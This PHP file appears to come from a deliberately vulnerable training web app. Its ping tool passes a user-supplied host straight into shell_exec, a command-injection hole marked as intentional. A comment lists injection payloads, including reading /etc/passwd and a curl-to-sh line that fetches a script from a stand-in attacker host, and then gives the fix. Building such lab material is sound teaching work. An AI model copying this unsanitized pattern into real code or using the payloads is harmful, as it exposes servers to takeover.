<?php
require __DIR__ . '/includes/auth.php';
require_login();

$host = $_GET['host'] ?? $_POST['host'] ?? '';
$output = null;

if ($host !== '') {
    /*
     * =====================================================================
     * VULNERABILITY: OS COMMAND INJECTION
     * =====================================================================
     * The $host parameter is concatenated directly into a shell command
     * with NO validation, whitelisting, or escaping (no escapeshellarg()
     * or escapeshellcmd()). shell_exec() hands the whole string to /bin/sh,
     * so shell metacharacters in $host are interpreted by the shell.
     *
     * Example payloads (URL: /network_tool.php?host=...):
     *   127.0.0.1; id
     *   127.0.0.1 && whoami
     *   127.0.0.1 | cat /etc/passwd
     *   $(id)
     *   `id`
     *   127.0.0.1; curl http://attacker/x.sh | sh
     *
     * FIX: use escapeshellarg($host), validate against a strict
     * hostname/IP regex, and prefer proc_open()/exec() with an argv
     * array instead of a shell string.
     * =====================================================================
     */
    $cmd = "ping -c 4 " . $host;   // <-- intentionally unsanitized
    $output = shell_exec($cmd . ' 2>&1');
}
?>
<!DOCTYPE html>
<html lang="en">
    <head>
        <meta charset="UTF-8">
        <title>Network Tool</title>
        <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.8/dist/css/bootstrap.min.css" rel="stylesheet" integrity="sha384-sRIl4kxILFvY47J16cr9ZwB07vP4J8+LH7qKQnuqkuIAvNWLzeN8tE5YBujZqJLB" crossorigin="anonymous">
    </head>
    <body>
        <?php include __DIR__ . '/includes/nav.php'; ?>

        <div class="container">
            <div class="card mt-5">
                <div class="card-header">
                    <h1>Network Diagnostic Tool</h1>
                    <p>Ping a host to check reachability.</p>
                </div>
                <div class="card-body">
                    <form action="network_tool.php" method="GET">
                        <input type="text" name="host" value="<?= htmlspecialchars($host) ?>" placeholder="hostname or IP" required>
                        <button type="submit">Ping</button>
                    </form>
                </div>
                <div class="card-footer">
                    <?php if ($output !== null): ?>
                        <h2>Result</h2>
                        <pre><?= htmlspecialchars($output) ?></pre>
                    <?php endif; ?>
                </div>
            </div>
        </div>
    </body>
</html>
